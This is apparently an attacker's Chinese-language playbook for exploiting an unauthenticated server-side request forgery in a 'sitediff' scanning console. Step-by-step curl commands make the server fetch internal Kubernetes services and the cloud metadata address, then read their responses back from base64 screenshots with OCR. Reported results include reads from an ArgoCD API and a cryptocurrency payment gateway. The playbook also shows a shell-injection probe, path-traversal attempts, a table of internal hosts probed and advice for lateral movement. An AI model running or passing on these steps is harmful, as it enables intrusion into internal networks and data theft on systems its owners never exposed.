# sitediff /api/scan 零鉴权任意 URL 服务端抓取 → 内网 HTTP 响应读取器

## 0. 一句话结论（能力分三档，按档用，别混用）

「sitediff 扫描控制台」（`/app/sitediff.py snapshot` 子进程 + headless Chromium + `/api/scan`、`/api/status`、`/api/reports`、`/v<a>-v<b>.html|.md`）在零 Cookie / 零 Token 下接受 `POST /api/scan`，`url` 未做任何白名单校验即进子进程 argv。

| 档 | 触发条件 | 产出 | 能力 |
|---|---|---|---|
| **A 盲打** | 抓取失败 / 非 2xx | `status=-1` 空快照 + 耗时 | 内网主机/端口存活 oracle（本地关端口 0.3s，黑洞地址 ~70s） |
| **B HTML 正文** | 目标为 HTML 且抓取成功 | 报告里的 `title` + 逐行可见正文 diff | 内网 HTML 页可见文本读取 |
| **C 截图 OCR（终档）** | `screenshot=true` **且同一 URL 连扫两次** | 对比报告 HTML 内嵌 `data:image/png;base64` 截图 | **任意内网 HTTP 响应正文读取，含 JSON** |

C 档是决定性升级：旧结论「`application/json` 只回 status=200 不回正文、截图通道未成立」**只对 B 档路径（screenshot=false、只看报告 diff）成立**。JSON 目标在报告 diff 里仍是空的，但截图里 Chromium 已把 JSON 美化渲染成可见文本，OCR 可逐字读出正文。等价于一个零凭据的内网任意 HTTP 响应读取器。

## 1. 前置条件与通道铁律

- 目标已部署 sitediff（`/app/sitediff.py`）且 `/api/scan` 未加鉴权；`/api/reports`、`/v<a>-v<b>.html|.md` 均匿名可读。
- 零账号 / 零 Cookie / 零 Authorization / 零 Token。
- **通道铁律**：`curl -sk --noproxy '*'` 直连；域名不解析时 `--resolve <host>:443:<IP>` 钉源站。走平台/本机 mitm 代理会 TLS EOF 或改写响应 = 第一号假阴性。
- 参数：`max_pages=1`；C 档必须 `screenshot=true`。
- **同一 URL 必须连发两次**：首扫只入基线，第二次才产出 `v<a>-v<b>` 对比报告。
- 扫描**任务互斥**：同一时刻只允许一个 job，并发 POST 返回 `{"error":"已有扫描正在运行，请等待完成。"}`。

## 2. 复现流程

### 2.0 基线：证明扫描器不是桩

```bash
H='https://<sitediff-host>'
curl -sk --noproxy '*' "$H/api/status"
# 200：job.status=success、returncode=0、version=<n>，
# log 含 `/usr/local/bin/python3 -u /app/sitediff.py snapshot <url> --max-pages 1` 与 `✓ title='...'`
curl -sk --noproxy '*' "$H/api/reports"
# 200 {"reports":[{"name":"v95-v96.html","url":"/v95-v96.html","title":"...","size":<B>}, ...]}
```

`/api/status` 的 log 还会逐字回显 Chromium 完整命令行（`--window-size=1280,2400 --screenshot=/app/snapshots/v<n>/screenshots/<name>.png --virtual-time-budget=6000`），可据此确认渲染参数。

### 2.1 A 档：盲打存活 oracle

```bash
curl -sk --noproxy '*' -X POST "$H/api/scan" -H 'Content-Type: application/json' \
  -d '{"url":"http://127.0.0.1:1/","max_pages":1,"screenshot":false}'
# 202 {"id":"<job>","status":"running"}
sleep 3; curl -sk --noproxy '*' "$H/api/status"
# 0.31s / status=-1 ⇒ 本地关闭端口（快速失败）
# 对 http://169.254.169.254/latest/meta-data/ 同法 → 70.2s / status=-1 ⇒ 真实 SYN 并等超时
```

0.31s vs 70.2s 的 200 倍耗时差 = 真实发起 TCP 连接，不是参数被丢弃。

### 2.2 B 档：HTML 页 title + 逐行正文

对受控 HTML 页扫两次，`GET /v<a>-v<b>.md` 零 Cookie 下载，正文逐字含：

```text
- 🟢 新增 title: 'INTERNAL-ONLY-MARKER-2785'
@@ -1 +1,3 @@
-This URL has no default content configured. ...
+SecretHeadingABC
+SECRET_BODY_TOKEN_9f3a2b
+link
```

`/v<a>-v<b>.html` 中还带 `<script type="application/json" id="sitediff-meta">{"va":"v19","vb":"v46","base_url":"..."}</script>`。

### 2.3 C 档（决定性）：报告内嵌截图 → base64 → OCR 读内网 JSON

```bash
# ① 打内网 JSON 接口（k8s Service 短名直接可用）
curl -sk --noproxy '*' -X POST "$H/api/scan" -H 'Content-Type: application/json' \
  -d '{"url":"http://argocd-server.argocd.svc.cluster.local/api/version","max_pages":1,"screenshot":true}'
# 202 {"id":"1a44c4a2f0e5","status":"running"}

# ② 轮询；同一 URL 再发一次拿到对比报告
curl -sk --noproxy '*' "$H/api/status"
# job.status=success / returncode=0 / version=96 / report="/v95-v96.html"
# log 逐字：
#   ... 抓取: http://argocd-server.argocd.svc.cluster.local/api/version
#   ✗ 抓取异常 (status=200)          ← status=200 说明 TCP+HTTP 全通，只是 JSON 不参与 diff
#   📸 截图已保存: screenshots/api-version.png

# ③ 匿名下载报告（零 Cookie）
curl -sk --noproxy '*' "$H/v95-v96.html" -o r.html
# 200 / 53154B，含 2 处 data:image/png;base64,...（各 17528B，1280x2400）

# ④ 解码 + OCR
python3 - <<'EOF'
import re,base64
h=open('r.html').read()
for i,(f,b) in enumerate(re.findall(r'data:image/(\w+);base64,([A-Za-z0-9+/=]+)',h)):
    open('shot_%d.png'%i,'wb').write(base64.b64decode(b))
EOF
tesseract shot_0.png stdout
```

OCR 逐字输出：

```text
Pretty-print ()

{"Version":"v3.3.6"}
```

⇒ **内网 ArgoCD API 的 JSON 正文被完整读出**。

同法第二个目标（不同命名空间的资金网关）：

```bash
# POST /api/scan {"url":"http://bepusdt.bepusdt.svc.cluster.local/","max_pages":1,"screenshot":true}  ×2
curl -sk --noproxy '*' "$H/v97-v98.html" -o p.html   # 200 / 2411624B
# 内嵌 2 张 773217B / 1030890B 截图，读得 title='一款更好用的个人加密货币收款网关'
```

**判据**：同一原语在两个不同内网目标上得到互异且与目标一致的响应（ArgoCD → `v3.3.6`；资金网关 → 独立 title），排除静态桩。

### 2.4 报告面取证命令

```bash
curl -sk --noproxy '*' "$H/api/reports" | jq '.reports[] | {name,url,title,size}'
curl -sk --noproxy '*' "$H/v<a>-v<b>.md"   -o r.md   && grep -nE "title|^[+-]" r.md
curl -sk --noproxy '*' "$H/v<a>-v<b>.html" -o r.html && grep -c 'data:image/png;base64,' r.html
```

## 3. 判据与证伪

| 观测 | 结论 |
|---|---|
| `/api/status` 有成功 job、log 含 `sitediff.py snapshot` 与 `✓ title=` | 扫描器真实工作，排除全站桩 |
| `127.0.0.1:1` → 0.31s / `status=-1`；link-local → ~70s / `status=-1` | A 档：真实出站连接 |
| 报告含 `新增 title:` + `+正文行` | B 档：HTML 可见文本读取成立 |
| 报告含 `data:image/png;base64,`，解码后 OCR 出目标正文 | **C 档：任意 HTTP 响应读取成立（终档）** |
| 报告只有 URL / 「新增页面·页面消失」，无 `data:image` | C 档不成立 —— 检查是否 `screenshot=true`、是否已对同一 URL 扫过两次 |
| 两个不同内网目标 OCR 结果互异且与各自服务一致 | 排除静态桩/缓存（必备交叉验证） |

**证伪条件**：若 `/v<a>-v<b>.html` 不含 `data:image/png;base64,`，或 OCR 无法从截图读出目标 JSON，则「任意内网 HTTP 响应读取器」不成立。实测两图各 17528B 且 OCR 逐字得到 `{"Version":"v3.3.6"}`，条件未出现。

## 4. 能力边界（严格，不超卖）

- C 档**只对 headless Chromium 能渲染的内容有效**：HTML、纯文本、被浏览器美化显示的 JSON 都可以；二进制、需要交互/鉴权头/特殊 UA 的响应、大量 JS 动态加载后仍拿不到的接口可能失败。
- **视口截断**：`--window-size=1280,2400`，超出部分会被截断（长 JSON 只读到首屏）。
- 截图**不能从静态路径取回**：`/snapshots/`、`/snapshots/v<n>/`、`/api/snapshots`、`/api/jobs`、`/snapshots/v<n>/screenshots/<id>.png` 全 404 ⇒ **唯一的取回通道是报告 HTML 里的 data URI**。
- B 档仍不回落响应头、状态码、HTML 源码、渲染前原始字节；状态码只能从 log 的 `status=200/401/-1` 三档旁证。
- 内网可达性是**命名空间级**，不可外推（同一原语在不同 pod/ns 的出向策略不同）。

## 5. 已证否的旁路（别重复走）

### 5.1 命令注入：阴性（结构性，不是没试）

```bash
POST /api/scan {"url":"http://127.0.0.1:1/;echo CMDINJ_MARKER_$(id -u)","max_pages":1,"screenshot":false}
```

`/api/status` 的 `job.log` 逐字回显：

```text
/usr/local/bin/python3 -u /app/sitediff.py snapshot http://127.0.0.1:1/;echo CMDINJ_MARKER_$(id -u) --max-pages 1 --no-screenshot
```

但 `$(id -u)` **未被求值**、`CMDINJ_MARKER` 后无 uid 数字；同批 `--help` 也被当成 URL 的一部分 ⇒ `url` 以 **argv 列表**传给 `sitediff.py`，不经 shell。**无命令注入，不要再打。**

### 5.2 静态面 / 路径穿越：封死

| 请求 | 响应 |
|---|---|
| `/..%2f..%2fapp%2fsitediff.py` | 400 / 150B |
| `/snapshots/../app/sitediff.py`、`/static/../app/sitediff.py`、`/reports/../app/sitediff.py`、`/app/sitediff.py` | 404 / 28B `{"error":"文件不存在"}` |
| `/snapshots/`、`/snapshots/v86/`、`/api/snapshots`、`/api/jobs`、`/snapshots/v65/screenshots/<id>.png` | 全 404 |

⇒ 想拿截图源码/原始 PNG，只能走报告 HTML 的 data URI。

## 6. 内网可达性实测（同一原语，每目标 1–2 发）

| 目标 | 观测 | 结论 |
|---|---|---|
| `argocd-server.argocd.svc.cluster.local/api/version` | 2.7s / `status=200` / OCR `{"Version":"v3.3.6"}` | DNS+TCP+HTTP 全通，正文可读 |
| `argocd-server.argocd.svc.cluster.local/api/v1/applications` | 1.9s / `status=401` | ArgoCD 匿名 read-only **未启用**（阳性否定） |
| `bepusdt.bepusdt.svc.cluster.local/` | 200，报告 2.4MB，读得网关首页 title | 可达 |
| `bepusdt.../admin` | `status=404` | 路径不存在 |
| `prometheus.monitoring.svc.cluster.local:9090/targets` | 2.7s / `status=-1` | 不可达（快速失败） |
| `prometheus-server.monitoring.svc.cluster.local/targets` | 0.3s / `status=-1` | 不可达 |
| `<公网IP>:10255/pods`（kubelet 只读口） | 0.4s / `status=-1` | 不可达 |
| `172.17.0.1:2375/version`（Docker API） | 71.1s / `status=-1` | 超时形态 = 丢包（非 refused） |
| `deploy-system.deploy-system.svc.cluster.local:8080/api/config` | 130.4s / `status=-1` + Chromium `--screenshot timed out after 60s` | 该命名空间出向被 NetworkPolicy 阻断 |

## 7. 附带情报：控制台零隔离

`/api/status` 的 log 会回显**其他使用者历史提交的目标**（基线 URL、内网 IP、k8s Service 名等），说明该控制台无租户隔离、多方共用 —— 本身就是一份免费的内网资产线索清单。

## 8. 失败常见原因

| 现象 | 原因 / 处置 |
|---|---|
| `000` / TLS EOF / `502` | 走了代理。`unset` 全部 `*_proxy` + `--noproxy '*'`；必要时 `--resolve` 钉源站 |
| `{"error":"已有扫描正在运行，请等待完成。"}` | 任务互斥；先轮询到 success 再发下一发 |
| `/api/reports` 没有新对比报告 | 首扫只是基线；**同一 URL 必须连发两次** |
| 报告里没有 `data:image` | `screenshot=false`，或目标抓取失败（看 log `✗ 抓取异常`） |
| 报告有截图但 OCR 读不出 | 目标内容在 1280x2400 视口之外被截断；或图片是空白页/错误页（先看 PNG 体积，正常内容页通常 >10KB） |
| JSON 目标在 `.md` 里什么都没有 | 正常：JSON 不参与 diff。改用 C 档看截图 |
| `/api/status` 长时间 `running` | 目标侧超时更长（黑洞目标实测 130s）；继续轮询，别重复提交 |

## 9. 相关条目

- 同主机群的其他零鉴权面：私有 Docker Registry v2 匿名读写 + 部署控制面（`/api/projects` 回吐 K8s manifest 与明文数据库口令）、ingress-nginx admission webhook 8443 公网暴露 —— 与本条同属一个 ingress 上的独立 vhost 面，互不共享鉴权实现。
- 横向阶段拿到 k8s Service 短名后，优先用 C 档做「正文读取」，用 A 档耗时做「存活/不可达判别」，两者交叉再决定是否投入更深利用。